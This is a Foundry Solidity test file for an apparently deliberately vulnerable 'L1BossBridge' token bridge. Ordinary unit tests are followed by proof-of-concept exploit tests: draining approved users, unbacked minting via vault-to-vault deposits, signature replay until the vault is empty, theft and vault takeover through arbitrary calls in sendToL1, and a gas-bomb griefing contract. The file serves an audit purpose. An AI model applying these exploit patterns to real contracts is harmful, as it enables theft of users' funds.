// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { Test, console2 } from "forge-std/Test.sol";
import { ECDSA } from "@openzeppelin/contracts/utils/cryptography/ECDSA.sol";
import { MessageHashUtils } from "@openzeppelin/contracts/utils/cryptography/MessageHashUtils.sol";
import { Ownable } from "@openzeppelin/contracts/access/Ownable.sol";
import { Pausable } from "@openzeppelin/contracts/utils/Pausable.sol";
import { L1BossBridge, L1Vault } from "../src/L1BossBridge.sol";
import { IERC20 } from "@openzeppelin/contracts/interfaces/IERC20.sol";
import { L1Token } from "../src/L1Token.sol";

contract L1BossBridgeTest is Test {
    event Deposit(address from, address to, uint256 amount);

    address deployer = makeAddr("deployer");
    address user = makeAddr("user");
    address userInL2 = makeAddr("userInL2");
    Account operator = makeAccount("operator");

    L1Token token;
    L1BossBridge tokenBridge;
    L1Vault vault;

    function setUp() public {
        vm.startPrank(deployer);

        // Deploy token and transfer the user some initial balance
        token = new L1Token();
        token.transfer(address(user), 1000e18);

        // Deploy bridge
        tokenBridge = new L1BossBridge(IERC20(token));
        vault = tokenBridge.vault();

        // Add a new allowed signer to the bridge
        tokenBridge.setSigner(operator.addr, true);

        vm.stopPrank();
    }

    function testDeployerOwnsBridge() public {
        address owner = tokenBridge.owner();
        assertEq(owner, deployer);
    }

    function testBridgeOwnsVault() public {
        address owner = vault.owner();
        assertEq(owner, address(tokenBridge));
    }

    function testTokenIsSetInBridgeAndVault() public {
        assertEq(address(tokenBridge.token()), address(token));
        assertEq(address(vault.token()), address(token));
    }

    function testVaultInfiniteAllowanceToBridge() public {
        assertEq(token.allowance(address(vault), address(tokenBridge)), type(uint256).max);
    }

    function testOnlyOwnerCanPauseBridge() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());
    }

    function testNonOwnerCannotPauseBridge() public {
        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.pause();
    }

    function testOwnerCanUnpauseBridge() public {
        vm.startPrank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());

        tokenBridge.unpause();
        assertFalse(tokenBridge.paused());
        vm.stopPrank();
    }

    function testNonOwnerCannotUnpauseBridge() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();
        assertTrue(tokenBridge.paused());

        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.unpause();
    }

    function testInitialSignerWasRegistered() public {
        assertTrue(tokenBridge.signers(operator.addr));
    }

    function testNonOwnerCannotAddSigner() public {
        vm.expectRevert(abi.encodeWithSelector(Ownable.OwnableUnauthorizedAccount.selector, address(this)));
        tokenBridge.setSigner(operator.addr, true);
    }

    function testUserCannotDepositWhenBridgePaused() public {
        vm.prank(tokenBridge.owner());
        tokenBridge.pause();

        vm.startPrank(user);
        uint256 amount = 10e18;
        token.approve(address(tokenBridge), amount);

        vm.expectRevert(Pausable.EnforcedPause.selector);
        tokenBridge.depositTokensToL2(user, userInL2, amount);
        vm.stopPrank();
    }

    function testUserCanDepositTokens() public {
        vm.startPrank(user);
        uint256 amount = 10e18;
        token.approve(address(tokenBridge), amount);

        vm.expectEmit(address(tokenBridge));
        emit Deposit(user, userInL2, amount);
        tokenBridge.depositTokensToL2(user, userInL2, amount);

        assertEq(token.balanceOf(address(tokenBridge)), 0);
        assertEq(token.balanceOf(address(vault)), amount);
        vm.stopPrank();
    }

    function testUserCannotDepositBeyondLimit() public {
        vm.startPrank(user);
        uint256 amount = tokenBridge.DEPOSIT_LIMIT() + 1;
        deal(address(token), user, amount);
        token.approve(address(tokenBridge), amount);

        vm.expectRevert(L1BossBridge.L1BossBridge__DepositLimitReached.selector);
        tokenBridge.depositTokensToL2(user, userInL2, amount);
        vm.stopPrank();
    }

    function testUserCanWithdrawTokensWithOperatorSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;
        uint256 userInitialBalance = token.balanceOf(address(user));

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        assertEq(token.balanceOf(address(vault)), depositAmount);
        assertEq(token.balanceOf(address(user)), userInitialBalance - depositAmount);

        (uint8 v, bytes32 r, bytes32 s) = _signMessage(_getTokenWithdrawalMessage(user, depositAmount), operator.key);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);

        assertEq(token.balanceOf(address(user)), userInitialBalance);
        assertEq(token.balanceOf(address(vault)), 0);
    }

    function testUserCannotWithdrawTokensWithUnknownOperatorSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;
        uint256 userInitialBalance = token.balanceOf(address(user));

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        assertEq(token.balanceOf(address(vault)), depositAmount);
        assertEq(token.balanceOf(address(user)), userInitialBalance - depositAmount);

        (uint8 v, bytes32 r, bytes32 s) =
            _signMessage(_getTokenWithdrawalMessage(user, depositAmount), makeAccount("unknownOperator").key);

        vm.expectRevert(L1BossBridge.L1BossBridge__Unauthorized.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function testUserCannotWithdrawTokensWithInvalidSignature() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);
        uint8 v = 0;
        bytes32 r = 0;
        bytes32 s = 0;

        vm.expectRevert(ECDSA.ECDSAInvalidSignature.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function testUserCannotWithdrawTokensWhenBridgePaused() public {
        vm.startPrank(user);
        uint256 depositAmount = 10e18;

        token.approve(address(tokenBridge), depositAmount);
        tokenBridge.depositTokensToL2(user, userInL2, depositAmount);

        (uint8 v, bytes32 r, bytes32 s) = _signMessage(_getTokenWithdrawalMessage(user, depositAmount), operator.key);
        vm.startPrank(tokenBridge.owner());
        tokenBridge.pause();

        vm.expectRevert(Pausable.EnforcedPause.selector);
        tokenBridge.withdrawTokensToL1(user, depositAmount, v, r, s);
    }

    function _getTokenWithdrawalMessage(address recipient, uint256 amount) private view returns (bytes memory) {
        return abi.encode(
            address(token), // target
            0, // value
            abi.encodeCall(IERC20.transferFrom, (address(vault), recipient, amount)) // data
        );
    }

    /**
     * Mocks part of the off-chain mechanism where there operator approves requests for withdrawals by signing them.
     * Although not coded here (for simplicity), you can safely assume that our operator refuses to sign any withdrawal
     * request from an account that never originated a transaction containing a successful deposit.
     */
    function _signMessage(
        bytes memory message,
        uint256 privateKey
    )
        private
        pure
        returns (uint8 v, bytes32 r, bytes32 s)
    {
        return vm.sign(privateKey, MessageHashUtils.toEthSignedMessageHash(keccak256(message)));
    }

    /**
     * @notice PoC: Arbitrary 'from' address in depositTokensToL2 allows an attacker 
     * to drain tokens from any user who has granted allowance to the bridge.
     */
    function testCanMoveApprovedTokensFromOtherUsers() public {
        // User approve tokens to bridge
        vm.prank(user);
        token.approve(address(tokenBridge), type(uint256).max);

        // Attacker bridge tokens on behalf of user to his address
        uint256 depositAmount = token.balanceOf(user);
        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);
        vm.expectEmit(address(tokenBridge));
        emit Deposit(user, attacker, depositAmount);
        tokenBridge.depositTokensToL2(user, attacker, depositAmount);

        assertEq(token.balanceOf(user), 0);
        assertEq(token.balanceOf(address(vault)), depositAmount);
    }

    /**
     * @notice PoC: Using the vault's own address as the 'from' parameter in depositTokensToL2 
     * allows minting infinite tokens on L2 without increasing the amount of tokens 
     * locked in the L1 vault.
     */
    function testCanTransferTokensFromVaultToVault() public {
        deal(address(token), address(vault), 500 ether);

        uint256 vaultBalanceBefore = token.balanceOf(address(vault));
        console2.log("vaultBalanceBefore", vaultBalanceBefore);

        address attacker = makeAddr("attacker");
        vm.startPrank(attacker);

        // We can mint infinite tokens in the L1 without depositing them into the L1 vault
        for (uint256 i = 0; i < 10; i++) {            
            vm.expectEmit(address(tokenBridge));
            // Attacker bridge tokens on behalf of vault to his address
            emit Deposit(address(vault), attacker, vaultBalanceBefore);
            tokenBridge.depositTokensToL2(address(vault), attacker, vaultBalanceBefore);
        }

        uint256 vaultBalanceAfter = token.balanceOf(address(vault));
        console2.log("vaultBalanceAfter", vaultBalanceAfter);
        assertEq(vaultBalanceAfter, vaultBalanceBefore);
    }

    /**
     * @notice PoC: Lack of nonces or replay protection in withdrawTokensToL1 allows 
     * an attacker to reuse a single valid signature multiple times to drain the vault.
     */
    function testSignatureReplay() public {
        address attacker = makeAddr("attacker");
        // Assume the vault already holds some tokens
        uint256 vaultInitialBalance = 1000e18;
        uint attackerInitialBalance = 100e18;
        deal(address(token), address(vault), vaultInitialBalance);
        deal(address(token), address(attacker), attackerInitialBalance);

        // The attacker deposits tokens to the vault
        vm.startPrank(attacker);
        token.approve(address(tokenBridge), type(uint256).max);
        tokenBridge.depositTokensToL2(attacker, attacker, attackerInitialBalance);

        // Send the tokens back to L1
        // The operator is going to sign the withdrawal request
        bytes memory message = abi.encode(address(token), 0, abi.encodeCall(IERC20.transferFrom, (address(vault), attacker, attackerInitialBalance)));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, MessageHashUtils.toEthSignedMessageHash(keccak256(message)));
        
        while(token.balanceOf(address(vault)) > 0) {
            console2.log("token.balanceOf(address(attacker)) -> ", token.balanceOf(address(attacker)));
            console2.log("token.balanceOf(address(vault))    -> ", token.balanceOf(address(vault)));
            console2.log("");
            tokenBridge.withdrawTokensToL1(attacker, attackerInitialBalance, v, r, s);    
        } 
        
        assertEq(token.balanceOf(address(attacker)), vaultInitialBalance + attackerInitialBalance);
        assertEq(token.balanceOf(address(vault)), 0);
    }

    /**
     * @notice PoC: Stealing tokens from a user who has approved the Bridge.
     * Even though it requires a signature from an operator, it demonstrates that 
     * the bridge performs no validation on the action being executed, allowing 
     * a malicious (or compromised) signature to drain tokens from any user.
     */
    function testCanStealFromUserViaSendToL1() public {
        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        uint256 amount = 100e18;
        deal(address(token), victim, amount);

        // Victim approves the bridge (standard step for depositing)
        vm.prank(victim);
        token.approve(address(tokenBridge), amount);

        // Attacker obtains a signature for a transferFrom call from Victim to Attacker
        // instead of the intended transfer from Vault to a User.
        bytes memory maliciousMessage = abi.encode(
            address(token),
            0,
            abi.encodeCall(IERC20.transferFrom, (victim, attacker, amount))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, MessageHashUtils.toEthSignedMessageHash(keccak256(maliciousMessage)));

        // The bridge executes the call using its allowance on the victim's balance
        tokenBridge.sendToL1(v, r, s, maliciousMessage);

        assertEq(token.balanceOf(attacker), amount);
        assertEq(token.balanceOf(victim), 0);
    }

    /**
     * @notice PoC: Taking total control of the Vault.
     * Since the Bridge is the owner of the Vault, it can call vault.approveTo(...)
     * via sendToL1 and grant an attacker unlimited permission to drain the vault 
     * without needing further bridge signatures.
     */
    function testCanDrainVaultViaApproveTo() public {
        address attacker = makeAddr("attacker");
        uint256 vaultBalance = 1000e18;
        deal(address(token), address(vault), vaultBalance);

        // Attacker gets a signature to call the Vault's approveTo function
        bytes memory maliciousMessage = abi.encode(
            address(vault),
            0,
            abi.encodeCall(L1Vault.approveTo, (attacker, type(uint256).max))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, MessageHashUtils.toEthSignedMessageHash(keccak256(maliciousMessage)));

        // The Bridge (which is the Vault's owner) executes the approval
        tokenBridge.sendToL1(v, r, s, maliciousMessage);

        // Now the attacker has direct permission from the Vault and can bypass the bridge
        vm.prank(attacker);
        token.transferFrom(address(vault), attacker, vaultBalance);

        assertEq(token.balanceOf(attacker), vaultBalance);
        assertEq(token.balanceOf(address(vault)), 0);
    }

    /**
     * @notice PoC: Gas Bomb / Griefing Attack.
     * Since sendToL1 allows arbitrary calls, an attacker can craft a signature 
     * for a call to a contract that consumes a massive amount of gas. 
     * If a relayer or the user themselves executes this, they will be charged 
     * for all that gas.
     */
    function testGasBombGriefing() public {
        GasBomb bomb = new GasBomb();
        address attacker = makeAddr("attacker");

        // The attacker gets a signature to call the 'explode' function
        bytes memory maliciousMessage = abi.encode(
            address(bomb),
            0,
            abi.encodeCall(bomb.explode, ())
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(operator.key, MessageHashUtils.toEthSignedMessageHash(keccak256(maliciousMessage)));

        // We measure gas before the call
        uint256 gasStart = gasleft();

        // The call will consume a lot of gas and then revert because of our test gas limit 
        // or simply fail the internal call.
        vm.prank(attacker);
        try tokenBridge.sendToL1(v, r, s, maliciousMessage) {
            // Should not reach here if it consumes all gas
        } catch {
            uint256 gasUsed = gasStart - gasleft();
            console2.log("Gas consumed by the 'Gas Bomb':", gasUsed);
            // In a real scenario, this could be millions of gas
            assertTrue(gasUsed > 100_000); 
        }
    }
}

contract GasBomb {
    function explode() external pure {
        // Consumes gas in a loop
        uint256 i = 0;
        while (i < 1000000) {
            i++;
        }
        // In a real attack, this would be much larger or an infinite loop 
        // to consume 63/64 of the caller's gas.
    }
}